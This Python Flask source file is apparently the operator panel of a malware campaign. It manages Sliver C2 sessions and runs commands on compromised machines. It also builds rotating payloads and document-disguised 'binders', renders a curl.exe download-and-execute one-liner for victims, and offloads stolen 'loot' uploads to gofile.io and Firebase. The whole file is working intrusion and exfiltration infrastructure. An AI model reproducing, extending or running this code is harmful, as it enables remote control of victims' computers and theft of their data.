#!/usr/bin/env python3
"""
app.py — RBH operator panel.

A thin Flask app over the build/rotation tooling. Served behind nginx at
/panel (X-Script-Name is honoured below so url_for stays correct), auth is a
single admin password from config/campaign.conf.

Pages:
    /           dashboard — campaign card, one-liner, services, manifest,
                GitHub-resolved values, rotate trigger + log
    /builds     published build dirs + per-file downloads
    /loot       placeholder (phase B — Firebase loot pipe)
"""

import base64
import csv
import functools
import glob
import hashlib
import hmac
import io
import json
import os
import re
import secrets
import shutil
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
import uuid
import zipfile
from datetime import datetime, timedelta, timezone
from zoneinfo import ZoneInfo
from pathlib import Path

from flask import (Flask, Response, abort, flash, redirect, render_template,
                   request, send_file, session, url_for)

import sliver_api  # gRPC client for the console; reports its own availability

ROOT = Path(os.environ.get("RBH_ROOT", "/opt/rbh-builder"))
CONF = ROOT / "config" / "campaign.conf"
PAYLOAD = Path("/srv/payload")
LOOT = Path("/srv/payload/loot")
LOG = ROOT / "logs" / "last-rotate.log"
ROTATE = ROOT / "tools" / "rotate.sh"
BUILD_BINDER = ROOT / "tools" / "build_binder.sh"
BUILD_JAR_BINDER = ROOT / "tools" / "build_jar_binder.sh"
DECOYS = ROOT / "decoys"
PATTERN = re.compile(r"^rbh-[0-9]{8}-[0-9]{4}$")
LOOT_BUILD_RE = re.compile(r"^rbh-[0-9]{8}-[0-9]{4}$")
LOOT_SERIAL_RE = re.compile(r"^[0-9A-Fa-f]{8}$")
LOOT_STAMP_RE = re.compile(r"^[0-9]{8}_[0-9]{6}$")
FILES = {"stage1.bin", "stage1.exe", "stage2.bin", "host.exe", "payload.dll", "manifest.txt", "collector.exe"}
BINDER_TYPES = {"pdf", "docx", "xlsx", "pptx", "png", "mp4", "xml", "ppt", "exe", "scr", "jar"}
# Hits: new sliver sessions, tailed read-only from the server log. Nothing
# here talks to sliver or writes to its state - it just watches the log file.
SLIVER_LOG = Path("/root/.sliver/logs/sliver.log")
HITS_FILE = ROOT / "logs" / "hits.json"
HITS_MAX = 5000
HITS_MATCH_WINDOW = 900     # seconds: how close a loot upload must be to a hit
SOFIA = ZoneInfo("Europe/Sofia")
SESSION_RE = re.compile(
    r"\[(\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2})Z\].*?Started new session.*?id: ([0-9a-f]+)")
# c2/http.go request lines carry the client address: "1.2.3.4:5678 - /path - UA"
IP_RE = re.compile(r"\] (\d{1,3}(?:\.\d{1,3}){3}):\d+ - ")

LOOT_MAGIC = b"LOOT01"
LOOT_NONCE_LEN = 12
LOOT_TAG_LEN = 16

app = Flask(__name__)
app.secret_key = (ROOT / "panel" / "secret.key").read_bytes().strip()
app.config["MAX_CONTENT_LENGTH"] = 64 * 1024 * 1024 + 1024
app.config.setdefault("SESSION_COOKIE_HTTPONLY", True)
app.config.setdefault("SESSION_COOKIE_SAMESITE", "Lax")


@app.after_request
def no_cache_views(resp):
    # The dev server can sit on a long rotate/build POST while the browser
    # keeps showing the old page; never let an authenticated view be cached.
    if resp.mimetype == "text/html":
        resp.headers["Cache-Control"] = "no-store"
    return resp

# One build/rotate at a time, in-process; the shell scripts take the same
# decision on the filesystem lock, this stops double clicks at the door.
BUILD_LOCK = threading.Lock()


class ScriptName:
    """ Honour nginx's X-Script-Name so the panel can live under /panel.
    Werkzeug derives routes from PATH_INFO, so both the prefix and the
    rewritten path are set here rather than relying on SCRIPT_NAME alone. """

    def __init__(self, wsgi):
        self.wsgi = wsgi

    def __call__(self, e, sr):
        prefix = e.get("HTTP_X_SCRIPT_NAME", "").strip()
        if prefix:
            e["SCRIPT_NAME"] = prefix
            path = e.get("PATH_INFO", "")
            if path == prefix:
                path = "/"
            elif path.startswith(prefix + "/"):
                path = path[len(prefix):]
            e["PATH_INFO"] = path
        return self.wsgi(e, sr)


app.wsgi_app = ScriptName(app.wsgi_app)


# --- csrf + log helpers --------------------------------------------------------

USERS_FILE = ROOT / "config" / "users.json"


def _hash_pw(password: str, salt: bytes = None) -> str:
    salt = salt or os.urandom(16)
    dk = hashlib.pbkdf2_hmac("sha256", password.encode(), salt, 200_000)
    return salt.hex() + ":" + dk.hex()


def _verify_pw(password: str, stored: str) -> bool:
    try:
        salt_hex, dk_hex = stored.split(":", 1)
        dk = hashlib.pbkdf2_hmac("sha256", password.encode(), bytes.fromhex(salt_hex), 200_000)
        return hmac.compare_digest(dk.hex(), dk_hex)
    except (ValueError, TypeError):
        return False


def load_users() -> dict:
    try:
        return json.loads(USERS_FILE.read_text())
    except (OSError, ValueError):
        return {}


def save_users(users: dict) -> None:
    USERS_FILE.parent.mkdir(parents=True, exist_ok=True)
    tmp = str(USERS_FILE) + ".tmp"
    Path(tmp).write_text(json.dumps(users, indent=1))
    os.chmod(tmp, 0o600)
    os.replace(tmp, USERS_FILE)


def ensure_users() -> None:
    """First start: seed the bootstrap admin from PANEL_USER/PANEL_PASSWORD."""
    if load_users():
        return
    name = conf().get("PANEL_USER", "") or "admin"
    pw = conf().get("PANEL_PASSWORD", "") or secrets.token_urlsafe(9)
    save_users({name: {"hash": _hash_pw(pw), "role": "admin"}})


def check_user(username: str, password: str):
    user = load_users().get(username)
    if user and _verify_pw(password, user.get("hash", "")):
        return user.get("role", "operator")
    return None




def csrf_token() -> str:
    token = session.get("csrf")
    if not token:
        token = secrets.token_hex(16)
        session["csrf"] = token
    return token


app.jinja_env.globals["csrf_token"] = csrf_token


@app.before_request
def csrf_check():
    # The chain's loot upload is a machine POST with no session - it is
    # authenticated by the pull key (nginx + the route itself) instead.
    if request.method == "POST" and request.endpoint != "loot_upload":
        token = session.get("csrf", "")
        given = request.form.get("_csrf", "")
        if not token or not hmac.compare_digest(token.encode(), given.encode()):
            abort(400)


WARN_RE = re.compile(r"(\bwarning\b|\bwarnings? generated\b|^\s*note:|\bWARN(ING)?\b)", re.IGNORECASE)


def strip_warnings(text: str) -> str:
    """Drop compiler/loader warning noise from logs shown in the panel."""
    if not text:
        return ""
    kept, hidden = [], 0
    for line in text.splitlines():
        if WARN_RE.search(line):
            hidden += 1
            continue
        kept.append(line)
    if hidden:
        kept.append(f"({hidden} warning lines hidden)")
    return "\n".join(kept)


# --- helpers -----------------------------------------------------------------

def conf() -> dict:
    """campaign.conf plus the unlocked vault, if any (vault wins).

    /run/rbh/secrets.env only exists after `tools/vault.sh unlock` - encrypted
    secrets stay unreadable at rest otherwise.
    """
    out = {}
    for path in (CONF, Path("/run/rbh/secrets.env")):
        try:
            text = path.read_text()
        except OSError:
            continue
        for line in text.splitlines():
            line = line.strip()
            if line and not line.startswith("#") and "=" in line:
                k, _, v = line.partition("=")
                out[k.strip()] = v.strip()
    return out


ensure_users()


def run(cmd, **kw):
    return subprocess.run(cmd, shell=isinstance(cmd, str), capture_output=True,
                          text=True, **kw)


def active(unit: str) -> str:
    r = run(["systemctl", "is-active", unit])
    return r.stdout.strip()


def manifest() -> dict:
    path = PAYLOAD / "manifest.txt"
    if not path.is_file():
        return {}
    out = {}
    for line in path.read_text().splitlines():
        if "=" in line:
            k, _, v = line.partition("=")
            out[k.strip()] = v.strip()
    return out


def builds() -> list:
    out = []
    for d in sorted(glob.glob(str(PAYLOAD / "rbh-*")), reverse=True):
        name = os.path.basename(d)
        if not PATTERN.fullmatch(name):
            continue
        try:
            mtime = os.path.getmtime(d)
            files = [(f, (Path(d) / f).stat().st_size) for f in sorted(os.listdir(d))
                     if f in FILES and (Path(d) / f).is_file()]
        except OSError:
            continue  # pruned between listdir and stat
        out.append({"name": name, "mtime": mtime, "files": files,
                    "when": time.strftime("%Y-%m-%d %H:%M UTC", time.gmtime(mtime)),
                    "total": sum(s for _, s in files)})
    return out


def github_values() -> dict:
    """Live values from GitHub — the IPs/domains the chain actually resolves."""
    c = conf()
    repo, pat = c.get("GITHUB_REPO", ""), c.get("GITHUB_PAT", "")
    out = {"vps": {}, "c2": {}, "error": ""}
    if not repo or not pat:
        out["error"] = "GITHUB_REPO / GITHUB_PAT not set in campaign.conf"
        return out
    try:
        for tag, fname in (("vps", c.get("GITHUB_FILE_VPS", "vps.txt")),
                           ("c2", c.get("GITHUB_FILE_C2", "c2.txt"))):
            req = urllib.request.Request(
                f"https://api.github.com/repos/{repo}/contents/{fname}?ref=main",
                headers={"Authorization": f"Bearer {pat}",
                         "Accept": "application/vnd.github.raw",
                         "User-Agent": "RuntimeBroker"})
            body = urllib.request.urlopen(req, timeout=10).read().decode("utf-8", "replace")
            for line in body.splitlines():
                line = line.strip()
                if line and not line.startswith("#") and "=" in line:
                    k, _, v = line.partition("=")
                    out[tag][k.strip()] = v.strip()
    except Exception as exc:  # noqa: BLE001 — the panel shows failures inline
        out["error"] = str(exc)
    return out


def login_required(fn):
    @functools.wraps(fn)
    def wrapper(*a, **kw):
        if not session.get("auth"):
            return redirect(url_for("login"))
        return fn(*a, **kw)
    return wrapper


def admin_required(fn):
    @functools.wraps(fn)
    def wrapper(*a, **kw):
        if not session.get("auth"):
            return redirect(url_for("login"))
        if session.get("role") != "admin":
            abort(403)
        return fn(*a, **kw)
    return wrapper


def opcfg_path() -> str:
    cfgs = sorted(glob.glob("/root/.sliver/configs/*.cfg"), key=os.path.getmtime)
    return cfgs[-1] if cfgs else ""


def log_tail(path: Path, lines: int = 80) -> str:
    if not path.is_file():
        return ""
    data = path.read_text(errors="replace").splitlines()
    return "\n".join(data[-lines:])


def journal_tail(unit: str, lines: int = 80) -> str:
    r = run(["journalctl", "-u", unit, "-n", str(lines), "--no-pager", "-o", "cat"])
    return r.stdout.strip()


# --- routes ------------------------------------------------------------------

@app.route("/login", methods=["GET", "POST"])
def login():
    if request.method == "POST":
        username = (request.form.get("username") or "").strip()
        given = request.form.get("password", "")
        role = check_user(username, given)
        if role:
            session.clear()
            session["auth"] = secrets.token_hex(16)
            session["user"] = username
            session["role"] = role
            return redirect(url_for("dashboard") if role == "admin" else url_for("binders_page"))
        time.sleep(1)  # fail closed, slow the brute force
    return render_template("login.html")


@app.route("/logout", methods=["POST"])
def logout():
    session.clear()
    return redirect(url_for("login"))


def stats_data() -> dict:
    """Numbers for the stats tab - all derived from hits, loot and the manifest."""
    hits_list = hits_entries()
    machines = loot_machines()
    m = manifest()
    build = m.get("build", "")

    per_day = {}
    for h in hits_list:
        try:
            day = datetime.fromtimestamp(float(h["ts"]), SOFIA).date().isoformat()
        except (KeyError, ValueError, OSError):
            continue
        per_day[day] = per_day.get(day, 0) + 1
    today = datetime.now(SOFIA).date()
    days = [(today - timedelta(days=n)).isoformat() for n in range(13, -1, -1)]
    chart = [{"day": d, "count": per_day.get(d, 0)} for d in days]
    peak = max([c["count"] for c in chart] + [1])

    active = sum(1 for h in hits_list if h.get("alive"))
    loot_count = sum(x.get("count", 0) for x in machines)
    loot_bytes = sum(x.get("total", 0) for x in machines)

    rotate_age = None
    rot_h = rotate_healthy()
    if rot_h.get("age") is not None:
        rotate_age = rot_h["age"]

    return {
        "hits_total": len(hits_list),
        "hits_today": per_day.get(today.isoformat(), 0),
        "active": active,
        "machines": len(machines),
        "loot_count": loot_count,
        "loot_bytes": loot_bytes,
        "build": build,
        "rotate_age_h": None if rotate_age is None else round(rotate_age / 3600, 1),
        "rotate_ok": rot_h.get("ok", False),
        "chart": chart,
        "peak": peak,
    }


def rotate_healthy() -> dict:
    """Age of the current build id vs now: the rotation timer's heartbeat."""
    m = manifest()
    build = m.get("build", "")
    match = re.fullmatch(r"rbh-(\d{4})(\d{2})(\d{2})-(\d{2})(\d{2})", build)
    if not match:
        return {"ok": False, "age": None, "build": build}
    try:
        when = datetime(*(int(x) for x in match.groups()), tzinfo=timezone.utc)
    except ValueError:
        return {"ok": False, "age": None, "build": build}
    age = (datetime.now(timezone.utc) - when).total_seconds()
    return {"ok": age < 26 * 3600, "age": age, "build": build}


_rotation_alerted = set()


def rotation_watchdog() -> None:
    """Daemon: one Discord nudge if the daily rotation goes stale."""
    while True:
        try:
            state = rotate_healthy()
            build = state.get("build", "")
            if not state.get("ok") and build and build not in _rotation_alerted:
                _rotation_alerted.add(build)
                age_h = round((state.get("age") or 0) / 3600, 1)
                _notify("rotate", f"rotation stale: build {build} is {age_h} h old")
        except Exception:
            pass
        time.sleep(1800)


def build_health() -> dict:
    """Sanity-check the published build: every manifest artifact present and
    not suspiciously small, and the current.exe alias alive."""
    m = manifest()
    build = m.get("build", "")
    issues, files = [], []
    if not build:
        return {"ok": False, "build": "", "issues": ["no manifest"], "files": []}
    for key in ("stage1", "stage2", "host", "dll", "loot"):
        rel = m.get(key)
        if not rel:
            if key in ("stage1", "stage2", "host", "dll"):
                issues.append(f"{key} not in manifest")
            continue
        path = PAYLOAD / rel.lstrip("/")
        try:
            size = path.stat().st_size
        except OSError:
            issues.append(f"{key} missing on disk")
            continue
        if size < 1024:
            issues.append(f"{key} suspiciously small ({size} B)")
        files.append({"key": key, "size": size, "name": path.name})
    if not (PAYLOAD / "current.exe").exists():
        issues.append("current.exe alias missing")
    return {"ok": not issues, "build": build, "issues": issues, "files": files}


@app.route("/")
@admin_required
def dashboard():
    c = conf()
    m = manifest()
    launch = m.get("launch", "")
    base = c.get("BASE_URL", "")
    key = c.get("KEY", "")
    one_liner = (f'curl.exe -sL -H "X-RBH-Key: {key}" {base}/s '
                 f'-o "%TEMP%\\s.exe" && "%TEMP%\\s.exe" --rbh-run={launch}')
    last_log = LOG.read_text(errors="replace") if LOG.is_file() else journal_tail("rbh-rotate")
    return render_template("dashboard.html", c=c, m=m, launch=launch,
                           rotating=BUILD_LOCK.locked(),
                           health=build_health(),
                           one_liner=one_liner, services={
                               "nginx": active("nginx"),
                               "sliver": active("sliver"),
                               "rotation": active("rbh-rotate.timer"),
                           }, github=github_values(),
                           last_log=strip_warnings(last_log)[-6000:])


@app.route("/builds")
@admin_required
def builds_page():
    return render_template("builds.html", builds=builds())


DIFF_ARTIFACTS = ["stage1.bin", "stage1.exe", "stage2.bin", "host.exe",
                  "payload.dll", "collector.exe"]


def _sha256(path) -> str:
    h = hashlib.sha256()
    try:
        with open(path, "rb") as f:
            for chunk in iter(lambda: f.read(1024 * 1024), b""):
                h.update(chunk)
    except OSError:
        return ""
    return h.hexdigest()


def artifact_table(build: str) -> dict:
    """name -> {size, hash} for one published build."""
    out = {}
    for name in DIFF_ARTIFACTS:
        path = PAYLOAD / build / name
        if path.is_file():
            st = path.stat()
            out[name] = {"size": st.st_size, "hash": _sha256(path)}
    return out


@app.route("/builds/diff")
@admin_required
def builds_diff():
    names = [d.name for d in PAYLOAD.iterdir()
             if d.is_dir() and PATTERN.fullmatch(d.name)] if PAYLOAD.is_dir() else []
    names.sort(reverse=True)
    a = request.args.get("a") or (names[0] if names else "")
    b = request.args.get("b") or (names[1] if len(names) > 1 else "")
    rows = []
    if a and b and PATTERN.fullmatch(a) and PATTERN.fullmatch(b):
        ta, tb = artifact_table(a), artifact_table(b)
        for name in DIFF_ARTIFACTS:
            ea, eb = ta.get(name), tb.get(name)
            if ea and eb:
                status = "same" if ea["hash"] == eb["hash"] else "changed"
            elif ea or eb:
                status = "missing"
            else:
                continue
            rows.append({"name": name, "a": ea, "b": eb, "status": status})
    return render_template("builds_diff.html", builds=names, a=a, b=b, rows=rows)


@app.route("/builds/<name>/download/<fname>")
@admin_required
def download(name, fname):
    if not PATTERN.fullmatch(name) or fname not in FILES:
        abort(404)
    path = PAYLOAD / name / fname
    if not path.is_file():
        abort(404)
    return send_file(path, as_attachment=True)


@app.route("/opcfg")
@admin_required
def opcfg():
    path = opcfg_path()
    if not path:
        abort(404)
    return send_file(path, as_attachment=True)


# --- console: run commands in a live session over sliver's gRPC ---------------
# Every command is written to an append-only audit log first-class: who ran
# what, in which session, and what status came back. The panel only ever
# talks to sliver through sliver_api (never the shell).

CONSOLE_AUDIT = ROOT / "logs" / "console_audit.jsonl"
CONSOLE_AUDIT_SHOWN = 50


def console_audit_entries(limit: int = CONSOLE_AUDIT_SHOWN) -> list:
    if not CONSOLE_AUDIT.is_file():
        return []
    out = []
    for line in CONSOLE_AUDIT.read_text(errors="replace").splitlines()[-limit:]:
        try:
            e = json.loads(line)
        except ValueError:
            continue
        try:
            e["when"] = datetime.fromtimestamp(float(e.get("ts") or 0), SOFIA) \
                .strftime("%Y-%m-%d %H:%M:%S")
        except (ValueError, OSError):
            e["when"] = "?"
        out.append(e)
    return out[::-1]


def console_audit_append(entry: dict) -> None:
    CONSOLE_AUDIT.parent.mkdir(parents=True, exist_ok=True)
    with CONSOLE_AUDIT.open("a", encoding="utf-8") as f:
        f.write(json.dumps(entry, ensure_ascii=False) + "\n")


def console_sessions():
    """(sessions with a display timestamp, error string or '')."""
    try:
        ss = sliver_api.sessions()
    except Exception as exc:
        return [], str(exc)
    for s in ss:
        try:
            s["when"] = datetime.fromtimestamp(s["checkin"], SOFIA) \
                .strftime("%Y-%m-%d %H:%M:%S")
        except (KeyError, ValueError, OSError):
            s["when"] = "?"
    return ss, ""


@app.route("/console")
@admin_required
def console_page():
    ss, err = console_sessions()
    return render_template("console.html", sessions=ss, audit=console_audit_entries(),
                           error=err or None, result=None, last_command="")


@app.route("/console/run", methods=["POST"])
@admin_required
def console_run():
    session_id = (request.form.get("session_id") or "").strip()
    command = (request.form.get("command") or "").strip()
    ss, err = console_sessions()
    target = next((s for s in ss if s["id"] == session_id), None)
    result = None
    if not err and target and command:
        status = "error"
        try:
            resp = sliver_api.execute(session_id, command)
            result = {"ok": resp["status"] == 0, "status": resp["status"],
                      "stdout": resp["stdout"], "stderr": resp["stderr"]}
            status = resp["status"]
        except Exception as exc:
            err = str(exc)
        console_audit_append({
            "ts": time.time(), "user": session.get("user"),
            "session_id": session_id, "session_name": target["name"],
            "command": command, "status": status,
        })
    elif not err:
        err = "Pick a live session and type a command."
    return render_template("console.html", sessions=ss, audit=console_audit_entries(),
                           error=err or None, result=result, last_command=command)


@app.route("/rotate", methods=["POST"])
@admin_required
def rotate():
    if not BUILD_LOCK.acquire(blocking=False):
        flash("A build is already running - wait for it to finish.", "bad")
        return redirect(url_for("dashboard"))
    try:
        # Synchronous: a full cycle is a couple of minutes (compile included).
        r = run(["bash", str(ROTATE)], cwd=str(ROOT), timeout=1800)
        LOG.parent.mkdir(parents=True, exist_ok=True)
        LOG.write_text((r.stdout or "") + (r.stderr or ""), errors="replace")
        flash("Rotation finished." if r.returncode == 0 else "Rotation failed - see the log.", 
              "ok" if r.returncode == 0 else "bad")
    finally:
        BUILD_LOCK.release()
    return redirect(url_for("dashboard"))


@app.route("/settings", methods=["POST"])
@admin_required
def settings():
    """Update campaign values (the baked fallbacks follow on the next rotate).
    A new pull key also re-renders the nginx gate — the artifact routes only
    serve requests carrying the key, so both sides must move together."""
    updates = {k: v.strip() for k, v in (
        ("BASE_URL", request.form.get("base_url")),
        ("KEY", request.form.get("key")),
        ("PANEL_PASSWORD", request.form.get("panel_password")),
    ) if v and v.strip()}

    # Values are shell-sourced (campaign.conf) and nginx-templated - reject
    # anything that could break out of either context.
    for key, value in updates.items():
        if key == "KEY" and not re.fullmatch(r"[A-Za-z0-9_-]{1,128}", value):
            flash("Key must be A-Za-z0-9_- (1-128 chars).", "bad")
            return redirect(url_for("dashboard"))
        if key == "BASE_URL" and not re.fullmatch(r"https?://[A-Za-z0-9._:/-]+", value):
            flash("Base URL must look like http://host:port.", "bad")
            return redirect(url_for("dashboard"))

    if updates:
        lines = CONF.read_text().splitlines()
        out, seen = [], set()
        for line in lines:
            key = line.strip().partition("=")[0].strip()
            if key in updates:
                out.append(f"{key}={updates[key]}")
                seen.add(key)
            else:
                out.append(line)
        for key, value in updates.items():
            if key not in seen:
                out.append(f"{key}={value}")
        tmp = str(CONF) + ".tmp"
        Path(tmp).write_text("\n".join(out) + "\n")
        os.replace(tmp, str(CONF))

        if "KEY" in updates or "PORT" in updates:
            c = conf()
            template = (ROOT / "nginx" / "rbh.conf").read_text()
            rendered = (template.replace("RBH_CAMPAIGN_KEY_PLACEHOLDER", c.get("KEY", ""))
                                .replace("RBH_PORT_PLACEHOLDER", c.get("PORT", "10013")))
            site = Path("/etc/nginx/sites-available/rbh")
            if site.parent.is_dir():
                site.write_text(rendered)
                run(["nginx", "-t"])
                run(["systemctl", "reload", "nginx"])
    return redirect(url_for("dashboard"))


# --- loot pipe ---------------------------------------------------------------

def _loot_key_ok() -> bool:
    """The chain's own key gate, re-checked at the panel boundary. Nginx has
    already rejected the wrong key — this is the second lock on the door."""
    given = request.headers.get("X-RBH-Key", "")
    expected = conf().get("KEY", "")
    if not expected:
        return False
    return hmac.compare_digest(expected.encode(), given.encode())


def _loot_gcm_key() -> bytes:
    """Same derivation as the implant: AES-256 key = SHA-256(campaign key)."""
    return hashlib.sha256(conf().get("KEY", "").encode()).digest()


# --- gofile offload -----------------------------------------------------------
#
# Blob storage on gofile.io: the upload API works with an account token, but
# listing is premium-only and direct download is JS-gated, so the VPS keeps a
# small index (URL + name per blob) and the operator downloads blobs from
# gofile in a browser (password shown on the page), then decrypts them through
# the panel. The blob itself never stays on the VPS.

GOFILE_UPLOAD = os.environ.get("GOFILE_UPLOAD_URL", "https://upload.gofile.io/uploadfile")
LOOT_INDEX = PAYLOAD / "loot_index.json"
GOFILE_PW_FILE = PAYLOAD / ".gofile_password"


def gofile_password() -> str:
    """Folder password shown in the panel. Configured value wins; otherwise a
    random one is generated once and kept (delete /srv/payload/.gofile_password
    to reroll)."""
    configured = conf().get("GOFILE_PASSWORD", "")
    if configured:
        return configured
    try:
        if GOFILE_PW_FILE.is_file():
            cached = GOFILE_PW_FILE.read_text().strip()
            if cached:
                return cached
    except OSError:
        pass
    pw = secrets.token_urlsafe(12)
    try:
        GOFILE_PW_FILE.write_text(pw)
        os.chmod(GOFILE_PW_FILE, 0o600)
    except OSError:
        pass
    return pw


def gofile_enabled() -> bool:
    return bool(conf().get("GOFILE_TOKEN", ""))


def _index_load() -> dict:
    try:
        return json.loads(LOOT_INDEX.read_text())
    except (OSError, ValueError):
        return {}


def _index_save(index: dict) -> None:
    tmp = str(LOOT_INDEX) + ".tmp"
    Path(tmp).write_text(json.dumps(index, indent=1))
    os.replace(tmp, LOOT_INDEX)


def gofile_upload(name: str, data: bytes) -> dict | None:
    """Upload one blob; returns the API data dict (url, id, ...) or None."""
    try:
        boundary = "rbh" + base64.b16encode(os.urandom(8)).decode()
        body = (f"--{boundary}\r\nContent-Disposition: form-data; name=\"token\"\r\n\r\n"
                f"{conf()['GOFILE_TOKEN']}\r\n"
                f"--{boundary}\r\nContent-Disposition: form-data; name=\"file\"; filename=\"{name}\"\r\n"
                f"Content-Type: application/octet-stream\r\n\r\n").encode() + data + \
               f"\r\n--{boundary}--\r\n".encode()
        req = urllib.request.Request(GOFILE_UPLOAD, data=body, headers={
            "Content-Type": f"multipart/form-data; boundary={boundary}"}, method="POST")
        resp = json.loads(urllib.request.urlopen(req, timeout=120).read())
        if resp.get("status") == "ok":
            return resp.get("data", {})
    except Exception:
        pass
    return None


def gofile_name_for(entry: dict) -> str:
    return entry.get("name", "") or ""


# --- firebase offload ---------------------------------------------------------
#
# Loot blobs leave the VPS disk when Firebase is configured:
#   Storage bucket (preferred): raw objects, no size ceiling.
#   Firestore (fallback): chunked documents, 1 MiB per doc.
# The implant is unchanged - it still POSTs to the panel.

FS_COLLECTION = "loot"
FS_CHUNK = 512 * 1024                  # raw bytes per chunk (~683 KB as base64)
FS_BASE = os.environ.get("FIREBASE_BASE_URL", "https://firestore.googleapis.com")
GS_BASE = os.environ.get("FIREBASE_STORAGE_URL", "https://storage.googleapis.com")
FS_TOKEN_URL = os.environ.get("FIREBASE_TOKEN_URL", "https://oauth2.googleapis.com/token")

_fs_cache = {"token": "", "expires": 0.0}


def storage_enabled() -> bool:
    c = conf()
    if not c.get("FIREBASE_BUCKET", ""):
        return False
    if GS_BASE != "https://storage.googleapis.com":
        return True   # local test server: no auth
    return Path(c.get("FIREBASE_SA", "/nonexistent")).is_file()


def firebase_enabled() -> bool:
    c = conf()
    if not c.get("FIREBASE_PROJECT", ""):
        return False
    if FS_BASE != "https://firestore.googleapis.com":
        return True   # local test server: no auth
    return Path(c.get("FIREBASE_SA", "/nonexistent")).is_file()


def _fs_project() -> str:
    return conf().get("FIREBASE_PROJECT", "")


def _fs_token(scope: str = "https://www.googleapis.com/auth/datastore") -> str:
    """Service-account OAuth token (RS256 JWT assertion), cached ~50 min."""
    if _fs_cache["token"] and time.time() < _fs_cache["expires"]:
        return _fs_cache["token"]
    if FS_BASE != "https://firestore.googleapis.com" or GS_BASE != "https://storage.googleapis.com":
        return "mock"   # local test server: no auth
    import json as _json
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import padding
    sa = _json.loads(Path(conf()["FIREBASE_SA"]).read_text())
    now = int(time.time())
    header = {"alg": "RS256", "typ": "JWT"}
    claims = {"iss": sa["client_email"], "scope": scope,
              "aud": FS_TOKEN_URL, "iat": now, "exp": now + 3600}
    b64u = lambda b: base64.urlsafe_b64encode(b).rstrip(b"=")
    signing_input = b64u(_json.dumps(header).encode()) + b"." + b64u(_json.dumps(claims).encode())
    key = serialization.load_pem_private_key(sa["private_key"].encode(), password=None)
    sig = key.sign(signing_input, padding.PKCS1v15(), hashes.SHA256())
    assertion = (signing_input + b"." + b64u(sig)).decode()
    body = urllib.parse.urlencode({
        "grant_type": "urn:ietf:params:oauth:grant-type:jwt-bearer",
        "assertion": assertion}).encode()
    req = urllib.request.Request(FS_TOKEN_URL, data=body)
    resp = _json.loads(urllib.request.urlopen(req, timeout=15).read())
    _fs_cache["token"] = resp["access_token"]
    _fs_cache["expires"] = time.time() + 3000
    return _fs_cache["token"]


# --- storage bucket -----------------------------------------------------------

def _gs_bucket() -> str:
    return conf().get("FIREBASE_BUCKET", "")


def _gs_object(serial: str, build: str, stamp: str) -> str:
    return f"loot/{serial}/{build}/{stamp}.loot"


def gs_store_blob(serial: str, build: str, stamp: str, name: str, data: bytes) -> bool:
    """Upload one object with the machine name in its metadata."""
    try:
        bucket = _gs_bucket()
        obj = _gs_object(serial, build, stamp)
        boundary = "rbh" + base64.b16encode(os.urandom(8)).decode()
        meta = json.dumps({"name": obj, "metadata": {"machine": name or ""}}).encode()
        body = (f"--{boundary}\r\nContent-Type: application/json; charset=UTF-8\r\n\r\n".encode() + meta +
                f"\r\n--{boundary}\r\nContent-Type: application/octet-stream\r\n\r\n".encode() + data +
                f"\r\n--{boundary}--\r\n".encode())
        url = (f"{GS_BASE}/upload/storage/v1/b/{urllib.parse.quote(bucket)}/o"
               f"?uploadType=multipart&name={urllib.parse.quote(obj)}")
        req = urllib.request.Request(url, data=body, headers={
            "Authorization": f"Bearer {_fs_token('https://www.googleapis.com/auth/devstorage.read_write')}",
            "Content-Type": f"multipart/related; boundary={boundary}"}, method="POST")
        urllib.request.urlopen(req, timeout=60)
        return True
    except Exception:
        return False


def gs_fetch_blob(serial: str, build: str, stamp: str) -> bytes | None:
    try:
        bucket = _gs_bucket()
        obj = _gs_object(serial, build, stamp)
        url = (f"{GS_BASE}/storage/v1/b/{urllib.parse.quote(bucket)}/o/"
               f"{urllib.parse.quote(obj, safe='')}?alt=media")
        req = urllib.request.Request(url, headers={
            "Authorization": f"Bearer {_fs_token('https://www.googleapis.com/auth/devstorage.read_only')}"})
        return urllib.request.urlopen(req, timeout=30).read()
    except Exception:
        return None


def gs_list_items() -> list:
    """All loot objects: (serial, build, stamp, machine, size, updated)."""
    items = []
    try:
        bucket = _gs_bucket()
        url = f"{GS_BASE}/storage/v1/b/{urllib.parse.quote(bucket)}/o?prefix=loot/"
        req = urllib.request.Request(url, headers={
            "Authorization": f"Bearer {_fs_token('https://www.googleapis.com/auth/devstorage.read_only')}"})
        page = json.loads(urllib.request.urlopen(req, timeout=20).read() or b"{}")
        for it in page.get("items", []):
            parts = it.get("name", "").split("/")
            if len(parts) != 4 or not parts[3].endswith(".loot"):
                continue
            items.append({
                "serial": parts[1], "build": parts[2],
                "stamp": parts[3][:-len(".loot")],
                "name": (it.get("metadata") or {}).get("machine", ""),
                "size": int(it.get("size", "0")),
                "created": int(it.get("updated_epoch", 0) or 0),
            })
    except Exception:
        pass
    return items


def _fs_request(method: str, doc: str = "", body: dict = None):
    project = _fs_project()
    url = f"{FS_BASE}/v1/projects/{project}/databases/(default)/documents/{FS_COLLECTION}"
    if doc:
        url += "/" + urllib.parse.quote(doc)
    headers = {"Authorization": f"Bearer {_fs_token()}"}
    data = None
    if body is not None:
        headers["Content-Type"] = "application/json"
        data = json.dumps(body).encode()
    req = urllib.request.Request(url, data=data, headers=headers, method=method)
    try:
        return json.loads(urllib.request.urlopen(req, timeout=20).read() or b"{}")
    except urllib.error.HTTPError as exc:
        if exc.code == 404:
            return None
        raise
    except ValueError:
        return {}


def _fs_fields(doc: dict) -> dict:
    return (doc or {}).get("fields", {})


def _fs_str(fields: dict, name: str) -> str:
    return fields.get(name, {}).get("stringValue", "")


def fs_store_blob(serial: str, build: str, stamp: str, name: str, data: bytes) -> bool:
    """Upload one blob (chunked) + its metadata. True on success."""
    try:
        meta_id = f"{serial}_{build}_{stamp}"
        chunks = [data[i:i + FS_CHUNK] for i in range(0, len(data), FS_CHUNK)]
        for i, chunk in enumerate(chunks):
            _fs_request("PATCH", f"{meta_id}_c{i}", {"fields": {
                "data": {"stringValue": base64.b64encode(chunk).decode()}}})
        _fs_request("PATCH", meta_id, {"fields": {
            "serial": {"stringValue": serial},
            "build": {"stringValue": build},
            "stamp": {"stringValue": stamp},
            "name": {"stringValue": name or ""},
            "size": {"integerValue": str(len(data))},
            "chunks": {"integerValue": str(len(chunks))},
            "created": {"integerValue": str(int(time.time()))},
        }})
        return True
    except Exception:
        return False


